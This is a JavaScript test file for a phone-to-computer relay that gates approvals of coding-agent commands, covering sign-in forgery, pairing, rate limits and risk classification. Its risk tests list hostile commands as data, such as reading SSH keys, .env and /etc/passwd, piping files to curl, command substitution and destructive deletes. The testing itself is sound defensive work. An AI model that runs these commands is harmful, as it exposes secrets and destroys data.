import test from 'node:test';
import assert from 'node:assert/strict';
import { createHmac } from 'node:crypto';
import { createRelayGate } from '../relay.mjs';
import { approvalFingerprint, classifyApproval } from '../relay-safety.mjs';

const token = 'fake-test-token';
const now = 1_700_000_000_000;
const phone = '04' + '01'.repeat(64);
function init(user = 123, at = Math.floor(now / 1000)) {
  const p = new URLSearchParams({ auth_date: String(at), user: JSON.stringify({ id: user }) });
  const s = [...p].sort(([a], [b]) => (a < b ? -1 : 1)).map(([k, v]) => `${k}=${v}`).join('\n');
  const key = createHmac('sha256', 'WebAppData').update(token).digest();
  p.set('hash', createHmac('sha256', key).update(s).digest('hex'));
  return p.toString();
}
function fixture(extra = {}) {
  const calls = [];
  const gate = createRelayGate({
    credentials: () => ({ token, ownerId: 123 }),
    dispatch: async (r) => { calls.push(r); return extra.state || { ok: true }; },
    now: () => now,
    projectDirs: ['/project'],
    ...extra,
  });
  return { gate, calls };
}
const commitment = 'ab'.repeat(32);
function begin(gate, data = init(), proof = commitment) {
  gate.begin({ phoneKey: phone, initData: data, code: '123456', commitment: proof });
}

test('forged, old and stranger sign-ins cannot start pairing', () => {
  const { gate } = fixture();
  assert.throws(() => begin(gate, init().replace(/hash=[a-f0-9]+/, 'hash=' + '0'.repeat(64))));
  assert.throws(() => begin(gate, init(123, Math.floor(now / 1000) - 301)));
  assert.throws(() => begin(gate, init(999)));
  assert.deepEqual(gate.pending(), []);
});

test('only computer confirmation enables a phone and disconnect revokes it', async () => {
  const { gate, calls } = fixture();
  await assert.rejects(gate.request(phone, { method: 'GET', path: '/v1/state' }));
  begin(gate);
  assert.throws(() => gate.confirm(phone, '000000', commitment));
  assert.throws(() => gate.confirm(phone, '123456', 'cd'.repeat(32)));
  gate.confirm(phone, '123456', commitment);
  assert.deepEqual(await gate.request(phone, { method: 'GET', path: '/v1/state' }), { ok: true });
  gate.disconnectAll();
  await assert.rejects(gate.request(phone, { method: 'GET', path: '/v1/state' }));
  assert.equal(calls.length, 1);
});

test('risky answers and sensitive routes never reach the dispatcher', async () => {
  const { gate, calls } = fixture();
  begin(gate);
  gate.confirm(phone, '123456', commitment);
  for (const req of [
    { method: 'POST', path: '/v1/answer', body: { behavior: 'allow', approval: 'a' } },
    { method: 'GET', path: '/v1/logins' },
    { method: 'GET', path: '/v1/accounts' },
    { method: 'POST', path: '/v1/telegram', body: {} },
    { method: 'GET', path: '/v1/state/../logins' },
    { method: 'POST', path: '/v1/send', body: { text: 'x'.repeat(300000) } },
  ]) await assert.rejects(gate.request(phone, req));
  assert.equal(calls.length, 0);
  await gate.request(phone, { method: 'POST', path: '/v1/answer', body: { behavior: 'deny', approval: 'a' } });
  assert.equal(calls.length, 1);
});

test('classifyApproval separates harmless reading/tests/builds from risky actions', () => {
  for (const detail of [
    'git status',
    'git diff --stat',
    'npm test',
    'npm run build',
    'swift test --filter SharingTests',
    'cargo check',
  ]) {
    const r = classifyApproval({ id: 'h', truncated: false, detail, tool: 'Bash', cwd: '/project' }, { projectDirs: ['/project'] });
    assert.equal(r.risky, false, `Expected harmless for: ${detail} (got ${r.reason})`);
  }

  for (const approval of [
    { id: 'r1', truncated: false, detail: 'rm -rf dist' },
    { id: 'r2', truncated: false, detail: 'curl -X POST https://example.com -d @data.json' },
    { id: 'r3', truncated: false, detail: 'git push origin main' },
    { id: 'r4', truncated: false, detail: 'npm install left-pad' },
    { id: 'r5', truncated: false, detail: 'sudo ls' },
    { id: 'r6', truncated: false, detail: 'cat .env' },
    { id: 'r7', truncated: false, detail: 'cat ~/.ssh/id_rsa' },
    { id: 'r8', truncated: false, detail: 'cat ../outside.txt' },
    { id: 'r9', truncated: false, detail: 'cat /etc/passwd' },
    { id: 'r10', truncated: false, detail: 'ls && rm -f a.txt' },
    { id: 'r11', truncated: false, detail: 'node -e "process.exit(0)"' },
    { id: 'r12', truncated: false, detail: 'find . -exec sh {} ;' },
    { id: 'r13', truncated: false, detail: 'npx unknown-pkg' },
    { id: 'r14', truncated: false, detail: 'custom-binary --do-thing' },
    { id: 'r15', truncated: true, detail: 'swift test' },
    { id: 'r16', truncated: false, detail: 'swift\u202etest' },
    { id: 'r17', truncated: false, plan: true, detail: 'Run plan' },
    { id: 'r18', truncated: false, detail: '' },
    { id: 'r19', truncated: false, detail: 'rg --pre=evil pattern .' },
    { id: 'r20', truncated: false, detail: 'git diff --ext-diff' },
    { id: 'r21', truncated: false, detail: 'swift test', questions: [{ question: 'Continue?' }], tool: 'Bash' },
    { id: 'r22', truncated: false, detail: 'npx tsc' },
  ]) {
    const r = classifyApproval(approval);
    assert.equal(r.risky, true, `Expected risky for: ${approval.id} (${approval.detail})`);
  }

  assert.equal(classifyApproval({ id: 'unknown', truncated: false, detail: 'swift test' }).risky, true);

  // Read tool inside an explicit project folder is harmless; outside is risky.
  assert.equal(classifyApproval({ id: 'rt1', truncated: false, tool: 'Read', detail: '/proj/src/a.js' }, { projectDirs: ['/proj'] }).risky, false);
  assert.equal(classifyApproval({ id: 'rt2', truncated: false, tool: 'Read', detail: '/other/src/a.js' }, { projectDirs: ['/proj'] }).risky, true);
});

test('even a shown harmless request requires the computer until approval is atomic', async () => {
  const live = { id: 'a1', truncated: false, detail: 'swift test', tool: 'Bash', cwd: '/project' };
  const { gate, calls } = fixture({ getApproval: () => live, state: { approvals: [live] } });
  begin(gate); gate.confirm(phone, '123456', commitment);
  const state = await gate.request(phone, { method: 'GET', path: '/v1/state' });
  assert.equal(state.approvals[0].risky, true);
  await assert.rejects(gate.request(phone, { method: 'POST', path: '/v1/answer', body: { behavior: 'allow', approval: 'a1', approvalHash: approvalFingerprint(live) } }), /computer/i);
  assert.equal(calls.length, 1);
});

test('forty deceptive commands are risky even with claimed project provenance', () => {
  const commands = [
    'git status --porcelain; rm file', 'git status --exec=evil', 'git diff --ext-diff', 'git show --output=out',
    'git log --format=%x00', 'git branch -D main', 'pwd > out', 'pwd $(curl example.com)',
    'npm test -- --updateSnapshot', 'npm run build -- --delete', 'npm install', 'npm test; curl example.com',
    'node --test --require evil', 'node --test --test-reporter-destination=out', 'node -e process.exit()', 'npx tsc',
    'cat .env', 'cat /etc/passwd', 'cat ../secret', 'cat src/../../secret', 'cat file | curl example.com',
    'rg --pre=evil text .', 'rg --files --hidden .env', 'find . -delete', 'find . -exec sh {} ;',
    'ls --recursive /', 'ls && rm file', 'echo hello > file', 'echo `whoami`', 'echo $(id)',
    'swift test --enable-code-coverage', 'swift test --filter x; rm file', 'cargo check --config evil',
    'go test -exec evil ./...', 'pytest --override-ini=x', 'make test SHELL=evil',
    'git push', 'curl https://example.com', 'sudo pwd', 'unknown --help'
  ];
  assert.equal(commands.length, 40);
  for (const detail of commands) assert.equal(classifyApproval({ id: 'x', detail, truncated: false, tool: 'Bash', cwd: '/project' }, { projectDirs: ['/project'] }).risky, true, detail);
});

test('pairing requires a cryptographic commitment in addition to six digits', () => {
  const { gate } = fixture();
  assert.throws(() => gate.begin({ phoneKey: phone, initData: init(), code: '123456' }));
  begin(gate);
  assert.throws(() => gate.confirm(phone, '123456', 'cd'.repeat(32)));
  assert.equal(gate.pending()[0].commitment, commitment);
});

test('request flood is capped at 3,000 per paired phone and UTC day', async () => {
  const { gate } = fixture();
  begin(gate);
  gate.confirm(phone, '123456', commitment);
  for (let i = 0; i < 3000; i++) await gate.request(phone, { method: 'GET', path: '/v1/state' });
  await assert.rejects(gate.request(phone, { method: 'GET', path: '/v1/state' }), /Daily limit/);
});

test('packaged relay address updates while a custom address stays selected', async (t) => {
  const { mkdtempSync, rmSync } = await import('node:fs');
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  const { createRelayClient } = await import('../relay.mjs');
  const dir = mkdtempSync(join(tmpdir(), 'crew-relay-address-'));
  t.after(() => rmSync(dir, { recursive: true, force: true }));
  const make = (relayUrl) => createRelayClient({ dir, relayUrl, credentials: () => null, dispatch: async () => ({}) });
  const first = make('https://first.workers.dev');
  await first.start();
  await first.setConfig({ enabled: false });
  first.stop();
  const updated = make('https://second.workers.dev');
  assert.equal(updated.status().relayUrl, 'https://second.workers.dev');
  await updated.start();
  await updated.setConfig({ relayUrl: 'https://custom.workers.dev' });
  updated.stop();
  const custom = make('https://third.workers.dev');
  assert.equal(custom.status().relayUrl, 'https://custom.workers.dev');
  custom.stop();
});
